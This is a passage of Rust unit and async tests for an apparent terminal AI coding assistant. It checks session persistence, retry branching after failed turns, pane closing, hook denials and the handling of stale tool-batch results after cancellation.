        assert_eq!(finish_new_session_for_test(&mut state, &sessions), !changed);
        let saved = sessions.load(&id.to_string()).unwrap();
        assert_eq!(saved.messages.len(), complete.messages.len());
        assert_eq!(
            saved.messages[0].content,
            if changed {
                "changed externally"
            } else {
                "message 0"
            }
        );
        if changed {
            assert_eq!(state.current_session.as_ref().unwrap().id, id);
            assert_eq!(state.messages.len(), 2);
        } else {
            assert_ne!(state.current_session.as_ref().unwrap().id, id);
            assert_eq!(saved.queued_inputs[0].text, "preserve after resume");
        }
    }
}

#[test]
fn new_session_refuses_active_work_and_ignores_stale_completion() {
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    assert!(prepare_new_session(&mut state).is_none());
    state.turn_lifecycle.fail();
    state.outcome_tracker.record_failure();
    let _request = prepare_new_session(&mut state).unwrap();
    let generation = state.session_load_generation;
    assert!(!apply_new_session_result(
        &mut state,
        Ok(()),
        generation.wrapping_sub(1)
    ));
    assert!(state.new_session_starting);
    assert!(apply_new_session_result(&mut state, Ok(()), generation));
    let id = state.current_session.as_ref().unwrap().id;
    assert!(!apply_new_session_result(&mut state, Ok(()), generation));
    assert_eq!(state.current_session.as_ref().unwrap().id, id);
}

#[tokio::test]
async fn pane_close_save_failure_keeps_owner_and_stale_completion_cannot_close_it() {
    let temp = tempfile::tempdir().unwrap();
    let blocked = temp.path().join("blocked-sessions");
    std::fs::write(&blocked, "not a directory").unwrap();
    let failed_store = session::SessionStore::new(&blocked);
    let mut state = failed_user_only_state(temp.path());
    state.current_session = Some(current_session_snapshot(&state));
    let source_id = state.current_session.as_ref().unwrap().id;
    let messages = state.messages.clone();
    let mut deck = state.pane_deck.take().unwrap();
    let second = state.new_pane_from();
    deck.split(
        &state,
        panes::SplitAxis::Vertical,
        second,
        ratatui::layout::Rect::new(0, 0, 280, 45),
    )
    .unwrap();
    state.pane_deck = Some(deck);
    let (tx, mut rx) = mpsc::unbounded_channel();
    start_pane_close_save(&mut state, &failed_store, &tx);
    assert!(state.pane_close_busy);
    let old_generation = state.pane_close_generation;
    let StreamMsg::PaneCloseSaved(result) = rx.recv().await.unwrap() else {
        panic!("expected pane save")
    };
    assert!(result.result.is_err());
    apply_pane_close_save(&mut state, *result);
    assert_eq!(state.pane_deck.as_ref().unwrap().len(), 2);
    assert_eq!(state.current_session.as_ref().unwrap().id, source_id);
    assert_eq!(state.messages, messages);
    assert!(state.pane_request.is_none());
    assert!(!state.pane_close_committed);
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("pane kept open"));

    let store = session::SessionStore::new(temp.path().join("sessions"));
    start_pane_close_save(&mut state, &store, &tx);
    let pane_id = state.pane_id;
    apply_pane_close_save(
        &mut state,
        PaneCloseSaveResult {
            pane_id,
            session_id: Some(source_id),
            generation: old_generation,
            result: Err("stale failure".into()),
        },
    );
    assert!(state.pane_close_busy);
    let StreamMsg::PaneCloseSaved(result) = rx.recv().await.unwrap() else {
        panic!("expected pane save")
    };
    apply_pane_close_save(&mut state, *result);
    assert!(state.pane_close_committed);
    assert!(matches!(
        state.pane_request,
        Some(panes::PaneRequest::Close)
    ));
    assert_eq!(
        store.load(&source_id.to_string()).unwrap().messages,
        messages
    );
    panes::close_focused(&mut state).unwrap();
    assert_eq!(state.pane_deck.as_ref().unwrap().len(), 1);
}

#[tokio::test]
async fn new_session_worker_saves_before_switching_without_provider_events() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = failed_user_only_state(temp.path());
    ensure_session_identity(&mut state);
    let old = state.current_session.as_ref().unwrap().id;
    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    start_new_session(&mut state, &sessions, &tx, &mut handle);
    assert_eq!(state.current_session.as_ref().unwrap().id, old);
    assert!(state.session_load_busy);
    let StreamMsg::NewSessionSaved { result, generation } = rx.recv().await.unwrap() else {
        panic!("only a session result is expected");
    };
    assert!(sessions.load(&old.to_string()).is_ok());
    assert!(apply_new_session_result(&mut state, result, generation));
    handle.unwrap().await.unwrap();
    assert!(rx.try_recv().is_err());
    assert!(state.request_store.snapshot().is_none());
}

#[test]
fn replacement_prompt_after_failed_user_turn_branches_cleanly() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join("sessions");
    let store = session::SessionStore::new(&sessions);
    let mut state = failed_user_only_state(temp.path());
    state.input_queue.enqueue("source queued draft");
    let source_id = save_current_session(&mut state, &store).unwrap();

    assert!(apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult::default(),
        "replacement prompt".into(),
        "replacement prompt".into(),
    ));

    let branch = state.current_session.as_ref().unwrap();
    assert_ne!(branch.id, source_id);
    assert_eq!(branch.parent.as_ref().unwrap().session_id, source_id);
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "replacement prompt");
    assert!(state.input_queue.is_empty());
    let source = store.load(&source_id.to_string()).unwrap();
    assert_eq!(source.messages.len(), 1);
    assert_eq!(source.messages[0].content, "failed request");
    assert_eq!(source.queued_inputs.len(), 1);
    let source_path = sessions.join(format!("{source_id}.json"));
    let source_before = std::fs::read(&source_path).unwrap();
    save_current_session(&mut state, &store).unwrap();
    assert_eq!(std::fs::read(&source_path).unwrap(), source_before);
}

#[test]
fn repeated_failed_user_replacements_never_accumulate_user_messages() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = failed_user_only_state(temp.path());
    let mut earlier_user = state.messages[0].clone();
    earlier_user.content = "earlier request".into();
    let mut earlier_answer = earlier_user.clone();
    earlier_answer.role = Role::Assistant;
    earlier_answer.content = "completed answer".into();
    state.messages.splice(0..0, [earlier_user, earlier_answer]);
    state.retry_boundary = Some(RetryBoundary::replay(2));
    for replacement in ["replacement one", "replacement two", "replacement three"] {
        assert!(apply_before_submit_hook_result(
            &mut state,
            &store,
            hooks::HookBatchResult::default(),
            replacement.into(),
            replacement.into(),
        ));
        assert_eq!(state.messages.len(), 3);
        assert_eq!(state.messages[0].content, "earlier request");
        assert_eq!(state.messages[1].content, "completed answer");
        assert_eq!(state.messages[2].content, replacement);
        assert!(state.current_session.as_ref().unwrap().parent.is_some());
        state.retry_boundary = Some(RetryBoundary::replay(2));
        state.turn_lifecycle.begin();
        state.turn_lifecycle.fail();
        state.outcome_tracker.record_failure();
    }
}

#[test]
fn failed_user_replacements_keep_bare_and_no_session_recovery_in_memory() {
    for bare in [true, false] {
        let temp = tempfile::tempdir().unwrap();
        let sessions = temp.path().join("sessions");
        let store = session::SessionStore::new(&sessions);
        let mut state = failed_user_only_state(temp.path());
        state.active_profile = if bare {
            runtime::ActiveProfile::Bare
        } else {
            runtime::ActiveProfile::Default
        };
        state.run_capabilities = runtime::RunCapabilities::for_run(&state.active_profile, !bare);

        assert!(apply_before_submit_hook_result(
            &mut state,
            &store,
            hooks::HookBatchResult::default(),
            "replacement".into(),
            "replacement".into(),
        ));

        assert!(state.current_session.as_ref().unwrap().parent.is_some());
        assert_eq!(state.messages.len(), 1);
        assert_eq!(state.messages[0].content, "replacement");
        assert!(!sessions.exists());
    }
}

#[test]
fn failed_user_replacement_branch_failure_restores_draft_and_history() {
    let temp = tempfile::tempdir().unwrap();
    let blocked = temp.path().join("not-a-directory");
    std::fs::write(&blocked, b"blocked").unwrap();
    let store = session::SessionStore::new(&blocked);
    let mut state = failed_user_only_state(temp.path());
    state.pending_attachment_context = Some("resolved attachment context".into());
    let before = serde_json::to_string(&state.messages).unwrap();

    assert!(!apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult::default(),
        "@file replacement draft".into(),
        "expanded replacement".into(),
    ));

    assert_eq!(state.input, "@file replacement draft");
    assert_eq!(state.input_cursor, state.input.len());
    assert_eq!(serde_json::to_string(&state.messages).unwrap(), before);
    assert_eq!(state.retry_boundary, Some(RetryBoundary::replay(0)));
    assert_eq!(
        state.pending_attachment_context.as_deref(),
        Some("resolved attachment context")
    );
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("no request sent"));
}

#[tokio::test]
async fn failed_user_replacement_branch_failure_prevents_provider_io_without_hooks() {
    let temp = tempfile::tempdir().unwrap();
    let blocked = temp.path().join("not-a-directory");
    std::fs::write(&blocked, b"blocked").unwrap();
    let store = session::SessionStore::new(&blocked);
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: format!("http://{}/v1", listener.local_addr().unwrap()),
            api_key: String::new(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();
    let mut state = failed_user_only_state(temp.path());
    ensure_session_identity(&mut state);
    let before = state.messages.clone();
    let (tx, _rx) = mpsc::unbounded_channel();
    let mut cancel_handle = None;
    let mut hook_generation = 0;
    let mut hook_handle = None;
    let mut pending_hook = None;
    let runner = hooks::HookRunner::new(Vec::new(), sandbox::SandboxMode::PolicyOnly);

    continue_tui_submission(
        &mut state,
        &config,
        &store,
        &tx,
        &mut cancel_handle,
        &runner,
        &mut hook_generation,
        &mut hook_handle,
        &mut pending_hook,
        "replacement draft".into(),
        "replacement draft".into(),
    );

    assert!(state.pending_filter_task.is_none());
    assert!(state.privacy_editor.is_none());
    assert_eq!(state.messages, before);
    assert!(hook_handle.is_none() && pending_hook.is_none());
    assert_eq!(state.input, "replacement draft");
    assert_eq!(state.messages.len(), 1);
    assert!(cancel_handle.is_none());
    assert!(state.request_store.snapshot().is_none());
    assert!(
        tokio::time::timeout(std::time::Duration::from_millis(100), listener.accept(),)
            .await
            .is_err()
    );
}

#[test]
fn rejected_failed_user_replacement_does_not_save_or_branch_source() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join("sessions");
    let store = session::SessionStore::new(&sessions);
    let mut state = failed_user_only_state(temp.path());
    let before = serde_json::to_string(&state.messages).unwrap();

    assert!(!apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult {
            denied: Some("review required".into()),
            contexts: Vec::new(),
            fail_closed: false,
        },
        "replacement draft".into(),
        "expanded replacement".into(),
    ));

    assert_eq!(state.input, "replacement draft");
    assert_eq!(serde_json::to_string(&state.messages).unwrap(), before);
    assert!(state.current_session.is_none());
    assert!(!sessions.exists());
}

#[test]
fn failed_user_replacement_preserves_resolved_attachment_context() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = failed_user_only_state(temp.path());
    state.pending_attachment_context = Some("resolved MCP resource".into());
    state
        .pasted_images
        .push(crate::image_content::normalize_rgba(1, 1, vec![0, 0, 0, 255]).unwrap());
    let marker = state.pasted_images[0].unavailable_marker();

    assert!(apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult::default(),
        "replacement with image".into(),
        "replacement with image".into(),
    ));

    assert_eq!(state.messages.len(), 1);
    assert!(state.messages[0].content.contains(&marker));
    assert_eq!(state.pasted_images.len(), 1);
    assert_eq!(
        state.pending_attachment_context.as_deref(),
        Some("resolved MCP resource")
    );
}

#[test]
fn partial_output_and_resolved_tool_turns_are_not_auto_replacement_branches() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = failed_user_only_state(temp.path());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "partial response".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    assert!(!prepare_failed_turn_replacement_branch(&mut state, &store).unwrap());
    assert!(state.current_session.is_none());

    state.messages[1].content.clear();
    state.messages[1].tool_calls = Some(vec![ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "resolved".into(),
        name: "read_file".into(),
        arguments: "{}".into(),
        status: ToolStatus::Done,
        output: Some("result".into()),
        started_at: None,
    }]);
    state.retry_boundary = Some(RetryBoundary::continuation(0, 2));
    assert!(!prepare_failed_turn_replacement_branch(&mut state, &store).unwrap());
    assert!(state.current_session.is_none());
    assert_eq!(state.messages.len(), 2);
}

#[test]
fn failed_user_replacement_waits_for_complete_paged_history() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join("sessions");
    let store = session::SessionStore::new(&sessions);
    let mut state = failed_user_only_state(temp.path());
    state.session_history = Some(crate::app::SessionHistoryState {
        storage_key: "saved".into(),
        session_id: uuid::Uuid::nil(),
        storage_generation: uuid::Uuid::nil(),
        start_index: 2,
        total_messages: 3,
        busy: false,
        request_older: false,
        request_full: false,
        resume_submit: false,
        generation: 1,
        error: None,
    });

    assert!(!apply_before_submit_hook_result(
        &mut state,
        &store,
        hooks::HookBatchResult::default(),
        "replacement".into(),
        "replacement".into(),
    ));

    assert_eq!(state.input, "replacement");
    assert_eq!(state.messages[0].content, "failed request");
    assert!(!sessions.exists());
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("complete saved history"));
}

#[test]
fn retry_saves_source_then_creates_an_immutable_child_branch() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.session_name = "failed work".into();
    state.cwd = temp.path().display().to_string();
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "original request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "partial response".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.retry_boundary = Some(RetryBoundary::replay(0));
    state.turn_lifecycle.begin();
    state.turn_lifecycle.fail();
    state.outcome_tracker.record_failure();

    prepare_retry_branch(&mut state, &store).unwrap();

    let branch = state.current_session.as_ref().unwrap();
    let parent = branch.parent.as_ref().unwrap();
    let source_path = temp.path().join(format!("{}.json", parent.session_id));
    let source_before = std::fs::read(&source_path).unwrap();
    let source = store.load(&parent.session_id.to_string()).unwrap();
    assert_eq!(source.messages.len(), 2);
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "original request");

    save_current_session(&mut state, &store).unwrap();

    assert_eq!(std::fs::read(source_path).unwrap(), source_before);
    assert_ne!(state.current_session.as_ref().unwrap().id, source.id);
}

#[test]
fn stale_retry_boundary_falls_back_to_latest_user_request() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path().join("sessions"));
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = temp.path().display().to_string();
    state.session_name = "stale retry".into();
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "earlier answer".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "retry this request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "partial".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    // Index 0 is Assistant after a history prepend shifted older messages in.
    state.retry_boundary = Some(RetryBoundary::replay(0));
    state.turn_lifecycle.begin();
    state.turn_lifecycle.fail();
    state.outcome_tracker.record_failure();

    prepare_retry_branch(&mut state, &store).unwrap();

    // Replay branches through the latest user request (index 1) and re-appends it.
    assert_eq!(state.messages.len(), 2);
    assert_eq!(state.messages[0].content, "earlier answer");
    assert_eq!(state.messages[1].role, Role::User);
    assert_eq!(state.messages[1].content, "retry this request");
    assert!(state
        .messages
        .iter()
        .all(|m| !m.content.contains("partial")));
    assert!(state.retry_boundary.is_none());
}

#[test]
fn history_prepend_shifts_retry_boundary_and_active_turn_start() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "current request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "working".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.retry_boundary = Some(RetryBoundary::continuation(0, 2));
    state.active_turn_start_message_count = Some(0);

    let older = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "older request".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "older answer".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    // Directly exercise the same prepend mutation used by history loading.
    let mut messages = older;
    messages.append(&mut state.messages);
    state.messages = messages;
    shift_retry_indices_for_history_prepend(
        &mut state.retry_boundary,
        &mut state.active_turn_start_message_count,
        2,
    );

    assert_eq!(
        state.retry_boundary,
        Some(RetryBoundary::continuation(2, 4))
    );
    assert_eq!(state.active_turn_start_message_count, Some(2));
    assert_eq!(state.messages[2].role, Role::User);
    assert_eq!(state.messages[2].content, "current request");
}

#[test]
fn session_replace_clears_stale_retry_indices() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.retry_boundary = Some(RetryBoundary::replay(1));
    state.active_turn_start_message_count = Some(1);
    let mut loaded = session::SessionV2::new(
        "loaded",
        "/tmp",
        "local",
        "model",
        vec![Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "fresh".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        }],
    );
    loaded.work_state = state
        .work_state
        .lock()
        .unwrap_or_else(|poison| poison.into_inner())
        .clone();

    apply_session_state(&mut state, loaded, false);

    assert!(state.retry_boundary.is_none());
    assert!(state.active_turn_start_message_count.is_none());
}

#[tokio::test]
async fn await_job_tool_batch_reports_waiting_for_managed_job() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-1".into(),
            name: "await_job".into(),
            arguments: r#"{"job_id":"00000000-0000-0000-0000-000000000001"}"#.into(),
            status: ToolStatus::Running,
            output: None,
            started_at: Some(chrono::Utc::now()),
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.current_model = Some(ModelInfo {
        id: "m".into(),
        provider: "p".into(),
        display_name: "m".into(),
    });

    let config = CaConfig::default_config();
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    let runner = test_hook_runner();
    let handle = start_completed_tool_batch(&mut state, &config, &tx, &runner);

    assert_eq!(
        state.status_message.as_deref(),
        Some("Waiting for managed job…")
    );
    assert!(handle.is_some());
    if let Some(handle) = handle {
        handle.await.unwrap();
    }
}

fn gated_tool_batch_state(call_id: &str) -> AppState {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = "/workspace/ca".into();
    state.turn_lifecycle.begin();
    state.stream_generation = 7;
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(vec![ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: call_id.into(),
            name: "await_job".into(),
            arguments: r#"{"job_id":"00000000-0000-0000-0000-000000000001"}"#.into(),
            status: ToolStatus::Running,
            output: None,
            started_at: Some(chrono::Utc::now()),
        }]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn tool_batch_loop_handles_tick_and_esc_while_batch_runs() {
    let call_id = "tool-batch-loop-tick-esc";
    let mut gate = install_tool_batch_test_gate(call_id);
    let mut state = gated_tool_batch_state(call_id);
    let config = CaConfig::default_config();
    let runner = test_hook_runner();
    let (tx, mut stream_rx) = tokio::sync::mpsc::unbounded_channel();
    let (event_tx, mut event_rx) = tokio::sync::mpsc::unbounded_channel();
    let store = session::SessionStore::new(
        std::env::temp_dir().join(format!("ca-tool-batch-loop-{}", uuid::Uuid::new_v4())),
    );

    let started = tokio::time::timeout(std::time::Duration::from_secs(2), async {
        start_completed_tool_batch(&mut state, &config, &tx, &runner)
    })
    .await
    .expect("start_completed_tool_batch returned while the batch was held");
    let mut tool_task_handle = started;
    assert!(tool_task_handle.is_some());
    gate.wait_until_entered().await;

    event_tx.send(tui::Event::Tick).unwrap();
    event_tx
        .send(tui::Event::Key(
            KeyCode::Esc,
            crossterm::event::KeyModifiers::NONE,
        ))
        .unwrap();

    let mut saw_tick = false;
    let mut saw_esc = false;
    let mut redraws = 0usize;
    let mut cancel_handle = None;
    let mut approval_task_handle = None;
    let mut goal_task_handle = None;
    tokio::time::timeout(std::time::Duration::from_secs(2), async {
        while !(saw_tick && saw_esc) {
            tokio::select! {
                Some(event) = event_rx.recv() => {
                    if matches!(event, tui::Event::Tick) {
                        state.advance_cursor_blink();
                        let _ = crate::tui::test_support::render_to_text(&state, 80, 24);
                        redraws += 1;
                        saw_tick = true;
                    } else {
                        let cwd = state.cwd.clone();
                        tui::input::handle_event(&mut state, &event, &cwd);
                        if matches!(
                            state.pending_input_action,
                            Some(tui::commands::InputAction::StopTurn)
                        ) {
                            state.pending_input_action = None;
                            stop_active_turn(
                                &mut state,
                                &store,
                                TurnTaskHandles {
                                    stream: &mut cancel_handle,
                                    tools: &mut tool_task_handle,
                                    approval: &mut approval_task_handle,
                                    goal: &mut goal_task_handle,
                                },
                            );
                            saw_esc = true;
                        }
                    }
                }
                Some(msg) = stream_rx.recv() => {
                    if let StreamMsg::ToolBatch(_, generation) = msg {
                        if generation == state.stream_generation {
                            panic!("held batch finished before tick and Esc");
                        }
                    }
                }
            }
        }
    })
    .await
    .expect("loop processed tick and Esc while the batch was held");

    assert!(saw_tick);
    assert_eq!(redraws, 1);
    assert!(saw_esc);
    assert_eq!(
        state.turn_lifecycle.outcome,
        activity::TurnOutcome::Cancelled
    );
    assert_eq!(
        state.status_message.as_deref(),
        Some("Stopped · draft kept")
    );
    assert_ne!(state.stream_generation, 7);

    gate.release();
    let stale = tokio::time::timeout(std::time::Duration::from_secs(2), stream_rx.recv()).await;
    let applied_status = state.status_message.clone();
    if let Ok(Some(StreamMsg::ToolBatch(outcome, generation))) = stale {
        assert_ne!(
            generation, state.stream_generation,
            "cancelled batch outcome must stay on the old generation"
        );
        if generation == state.stream_generation {
            for result in &outcome.results {
                apply_tool_result(
                    &mut state,
                    &result.tool_id,
                    &result.output,
                    ToolStatus::Done,
                );
            }
        }
    }
    assert_eq!(state.status_message, applied_status);
    assert_eq!(
        state.messages[0].tool_calls.as_ref().unwrap()[0].status,
        ToolStatus::Running
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn tool_batch_loop_ignores_stale_outcome_after_cancel() {
    let call_id = "tool-batch-loop-stale-cancel";
    let mut gate = install_tool_batch_test_gate(call_id);
    let mut state = gated_tool_batch_state(call_id);
    let config = CaConfig::default_config();
    let runner = test_hook_runner();
    let (tx, mut stream_rx) = tokio::sync::mpsc::unbounded_channel();
    let store = session::SessionStore::new(
        std::env::temp_dir().join(format!("ca-tool-batch-stale-{}", uuid::Uuid::new_v4())),
    );
    let started_generation = state.stream_generation;

    let mut tool_task_handle = tokio::time::timeout(std::time::Duration::from_secs(2), async {
        start_completed_tool_batch(&mut state, &config, &tx, &runner)
    })
    .await
    .expect("start_completed_tool_batch returned while the batch was held");
    gate.wait_until_entered().await;

    let mut cancel_handle = None;
    let mut approval_task_handle = None;
    let mut goal_task_handle = None;
    stop_active_turn(
        &mut state,
        &store,
        TurnTaskHandles {
            stream: &mut cancel_handle,
            tools: &mut tool_task_handle,
            approval: &mut approval_task_handle,
            goal: &mut goal_task_handle,
        },
    );
    assert_ne!(state.stream_generation, started_generation);
    assert_eq!(
        state.turn_lifecycle.outcome,
        activity::TurnOutcome::Cancelled
    );

    gate.release();
    let received = tokio::time::timeout(std::time::Duration::from_secs(2), stream_rx.recv()).await;
    match received {
        Ok(Some(StreamMsg::ToolBatch(outcome, generation))) => {
            assert_eq!(generation, started_generation);
            assert_ne!(generation, state.stream_generation);
            if generation == state.stream_generation {
                for result in &outcome.results {
                    apply_tool_result(
                        &mut state,
                        &result.tool_id,
                        &result.output,
                        ToolStatus::Error,
                    );
                }
            }
        }
        Ok(None) | Err(_) => {}
        Ok(Some(_)) => panic!("expected a tool-batch outcome or a cancelled worker"),
    }
    let _ = tx.send(StreamMsg::ToolBatch(
        crate::interaction::ToolBatchOutcome {
            results: vec![crate::app::ResolvedToolResult {
                output_source: None,
                tool_id: call_id.into(),
                output: "late cancelled batch".into(),
                status: crate::app::ResolvedToolStatus::Done,
                image: None,
                memory_proposal: None,
                mutation: None,
                command_observation: None,
            }],
            pending: Vec::new(),
            repository_revision_before: None,
            routed_capsule: None,
        },
        started_generation,
    ));
    let StreamMsg::ToolBatch(outcome, generation) = stream_rx.recv().await.unwrap() else {
        panic!("expected injected stale tool batch");
    };
    assert_ne!(generation, state.stream_generation);
    if generation == state.stream_generation {
        apply_tool_result(
            &mut state,
            &outcome.results[0].tool_id,
            &outcome.results[0].output,
            ToolStatus::Done,
        );
    }
    assert_eq!(
        state.messages[0].tool_calls.as_ref().unwrap()[0]
            .output
            .as_deref(),
        None
    );
    assert_eq!(
        state.messages[0].tool_calls.as_ref().unwrap()[0].status,
        ToolStatus::Running
    );
}

#[test]
fn bare_retry_branches_in_memory_without_creating_session_files() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join("sessions");
    let store = session::SessionStore::new(&sessions);
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&state.active_profile);
    state.cwd = temp.path().display().to_string();
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "retry this".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "partial".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.retry_boundary = Some(RetryBoundary::replay(0));

    prepare_retry_branch(&mut state, &store).unwrap();

    assert!(state.current_session.as_ref().unwrap().parent.is_some());
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "retry this");
    assert!(!sessions.exists());
}

#[test]
fn no_session_keeps_queue_retry_and_branches_in_memory_without_storage() {
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join("sessions");
    let store = session::SessionStore::new(&sessions);
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.run_capabilities =
        runtime::RunCapabilities::for_run(&runtime::ActiveProfile::Default, true);
    state.cwd = temp.path().display().to_string();
    state.input_queue.enqueue("process-only queued draft");
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "retry this".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "partial".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.retry_boundary = Some(RetryBoundary::replay(0));

    save_current_session(&mut state, &store).unwrap();
    assert_eq!(
        state.current_session.as_ref().unwrap().queued_inputs.len(),
        1
    );
    prepare_retry_branch(&mut state, &store).unwrap();

    assert!(state.current_session.as_ref().unwrap().parent.is_some());
    assert!(state.input_queue.is_empty());
    assert_eq!(state.messages.len(), 1);
    assert_eq!(state.messages[0].content, "retry this");
    assert!(!sessions.exists());
    assert!(state.run_capabilities.mcp);
    assert!(state.run_capabilities.skills);
    assert!(state.run_capabilities.hooks);
    assert!(state.run_capabilities.config_writes);
}

#[test]
fn disabled_session_commands_explain_bare_and_no_session_separately() {
    let bare = AppState {
        active_profile: runtime::ActiveProfile::Bare,
        run_capabilities: runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare),
        ..AppState::new(crate::context::ShellHistory::in_memory())
    };
    assert!(session_persistence_guidance(&bare, "Resume").contains("bare profile"));

    let no_session = AppState {
        run_capabilities: runtime::RunCapabilities::for_run(&runtime::ActiveProfile::Default, true),
        ..AppState::new(crate::context::ShellHistory::in_memory())
    };
    assert!(session_persistence_guidance(&no_session, "Resume").contains("--no-session"));
}

#[test]
fn sessions_browser_does_not_open_when_only_the_current_session_is_saved() {
    let temp = tempfile::tempdir().unwrap();
    let session_store = session::SessionStore::with_archive(
        temp.path().join("sessions"),
        temp.path().join("archive"),
    );
    let mut current =
        session::SessionV2::new("Current", "/workspace", "local", "coder", Vec::new());
    session_store.save(&mut current).unwrap();
